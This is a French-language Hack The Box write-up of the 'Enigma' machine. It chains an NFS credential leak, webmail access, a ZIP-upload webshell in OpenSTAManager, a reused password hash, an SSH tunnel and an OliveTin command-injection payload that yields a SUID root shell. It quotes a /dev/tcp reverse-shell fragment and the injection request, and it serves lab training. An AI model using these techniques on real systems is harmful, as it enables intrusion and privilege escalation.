---
title: "HTB Enigma — NFS, webmail et OliveTin en écoute locale"
date: 2026-12-09 02:10:00 +0100
categories: [CTF, Hack The Box]
tags: [htb, linux, nfs, roundcube, openstamanager, olivetin, pivot, privilege-escalation]
author: k3u5
description: "Machine Enigma : un export NFS livre des identifiants de messagerie, le webmail mène à un gestionnaire de support vulnérable, puis un service OliveTin en écoute locale permet d'atteindre root."
permalink: /posts/htb-enigma/
---

## Présentation du challenge

| Information | Détail |
|---|---|
| Plateforme | Hack The Box |
| Machine | Enigma |
| Système | Linux (Ubuntu) |
| Difficulté | Facile |
| Catégorie | Énumération multi-services, RCE web, pivot local |
| Objectifs | `user` et `root` |

Enigma est un challenge d'**enchaînement** : aucun service n'est décisif seul, mais chacun donne
la clé du suivant. C'est aussi une excellente démonstration du danger des services lancés sur
`127.0.0.1` — accessibles, mais seulement après un premier pied dans la machine.

## 1. Reconnaissance

Le scan complet révèle bien plus de services que les machines habituelles :

```text
22/tcp    ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16
80/tcp    http     nginx 1.24.0 (Ubuntu)   -> 302 vers enigma.htb
110/tcp   pop3     Dovecot
111/tcp   rpcbind  2-4 (RPC #100000)       <- NFS
143/tcp   imap     Dovecot
993/tcp   imaps    Dovecot
995/tcp   pop3s    Dovecot
2049/tcp  nfs      3 (RPC #100003)
+ ports RPC dynamiques : mountd, nlockmgr, status
```

La présence conjointe de RPC, NFS et d'une messagerie Dovecot oriente immédiatement la démarche :
il y a des fichiers partagés et un serveur de mail interne. Ce sont deux sources classiques
d'identifiants.

Le certificat du service mail donne le nom de domaine, et le site principal confirme l'histoire :
**Enigma Corp**, société de services informatiques.

## 2. Énumération

Trois hôtes virtuels coexistent :

| Vhost | Contenu |
|---|---|
| `enigma.htb` | page statique institutionnelle |
| `mail001.enigma.htb` | **Roundcube Webmail** |
| `support_001.enigma.htb` | **OpenSTAManager 2.9.8** (`assets/app.min.css?v=2.9.8`) |

L'export NFS est le point de départ. Un répertoire d'onboarding lisible en lecture seule contient
un document d'accueil de nouveaux employés, avec des identifiants de messagerie `[SECRET]`.

C'est une leçon en soi : **un export NFS mal cloisonné est une fuite d'identifiants**, même sans
aucune faille logicielle.

## 3. Accès initial

Avec les identifiants de messagerie, la connexion au webmail est directe. Le script utilisé
rejoue simplement le formulaire de connexion Roundcube :

```python
# exploit/roundcube_read.py — principe
s.post(f"{base}/?_task=login",
       data={"_user": utilisateur, "_pass": mot_de_passe, "_action": "login"})
# -> 200 "Roundcube Webmail :: Inbox"
```

La boîte de réception contient les identifiants d'administration du gestionnaire de support
**OpenSTAManager**. Le script est conservé dans le dossier `exploit/` et a servi de preuve : la
sortie montre « Login successful ».

## 4. Exploitation — RCE par mise à jour piégée

**OpenSTAManager 2.9.8** possède une fonction de mise à jour par module : l'administrateur peut
téléverser une archive ZIP contenant un module. Le contenu de l'archive est décompressé dans le
répertoire de l'application, sans validation de ce qu'elle contient.

La chaîne retenue :

1. activer les mises à jour dans l'interface d'administration ;
2. fabriquer en mémoire un ZIP contenant `modules/shell/shell.php` ;
3. le soumettre comme mise à jour ;
4. exécuter des commandes via le paramètre `?c=` sur le chemin du shell déployé.

Un détail piégeux : la requête d'upload renvoie **HTTP 500**, mais le fichier est bien écrit.
Conclure à l'échec sur la base du code HTTP aurait fait abandonner une piste valide. Le message
de l'outil dit explicitement `[+] Upload successful` malgré le 500 — il faut vérifier l'effet,
pas le statut.

On obtient alors un shell sous `www-data` :

```text
www-data@enigma:~/html/openstamanager/modules/shell$
```

Autre détail : les payloads de reverse shell classiques (`bash -c 'bash -i >& /dev/tcp/...'`,
`python3 -c ...`) ont **échoué par timeout**. Seule la variante `python -c` (sans le suffixe `3`)
a fonctionné. Sur une cible ancienne, la version du binaire disponible change tout.

## 5. Élévation de privilèges

Le passage à l'utilisateur humain exploite une mauvaise pratique : le hash bcrypt de `haris`
n'a **pas changé** après une réinitialisation de mot de passe. Le hash récupéré, puis cassé,
correspond donc à un mot de passe encore valide.

```bash
# via un pty (l'askpass ne suffit pas avec su)
su haris     # mot de passe [SECRET]
```

Une fois `haris`, deux actions sont menées :

1. dépôt d'une clé publique ED25519 dans `~/.ssh/authorized_keys` (le script de dépôt est
   conservé) ;
2. ouverture d'un tunnel SSH local vers un port non exposé :

```bash
ssh -i loot/haris_key -L 1337:127.0.0.1:1337 haris@<cible>
```

Le port **1337** n'est pas visible depuis l'extérieur. Il héberge **OliveTin**, un tableau de
bord de tâches qui exécute des commandes. La version présente (≤ 3000.10.0) est vulnérable à
**CVE-2026-27626** : la fonction `checkShellArgumentSafety()` ne filtre pas correctement les
arguments de type `password`, et les clés JSON des webhooks sont injectées sans vérification de
type.

```http
POST /api/olivetin.api.v1.OliveTinApiService/StartAction
{"bindingId": "backup_database", "db_pass": "'; <commande>;'"}
```

L'injection produit un bash SUID, puis la lecture du second objectif :

```bash
/tmp/rootbash -p -c 'id'
# euid=0(root)
```

## 6. Difficultés et fausses pistes

- **Le code HTTP 500 sur l'upload** était un faux négatif ; l'effet réel était positif.
- **Les reverse shells classiques ont échoué** : il a fallu adapter l'interpréteur disponible.
- **Aucun scan de vhost dédié n'a été archivé** : les vhosts `mail001` et `support_001` ont été
  identifiés par les scripts et les logs, pas par un fichier de fuzzing. C'est une lacune de
  traçabilité que je signale.
- Les flags d'une instance précédente figuraient encore dans les notes : ils ont été invalidés
  par un redémarrage. Il faut toujours relire les flags sur l'instance courante.

## 7. Récupération des objectifs

| Objectif | Emplacement | Statut |
|---|---|---|
| user | `/home/haris/user.txt` | obtenu |
| root | `/root/root.txt` | obtenu (`euid=0(root)`) |

Valeurs masquées : `[FLAG MASQUÉE]`.

## 8. Ce que j'ai appris

1. **NFS mal configuré = fuite de données.** `showmount` puis montage d'un export lisible est
   une étape d'énumération à part entière, souvent oubliée.
2. **Les services en `127.0.0.1` ne sont pas protégés**, ils sont seulement décalés : un tunnel
   SSH les rend accessibles.
3. **Un hash non invalidé est un mot de passe** après réinitialisation.
4. **Vérifier l'effet, pas le code HTTP** : un 500 peut accompagner un succès.

## 9. Références

- OpenSTAManager — mise à jour par module et déploiement d'archive
- OliveTin — injection d'arguments (CVE-2026-27626)
- Bonnes pratiques NFS (`root_squash`, restriction d'hôtes)

---

*Rédigé par k3u5 — recherche en cybersécurité et write-ups CTF.*
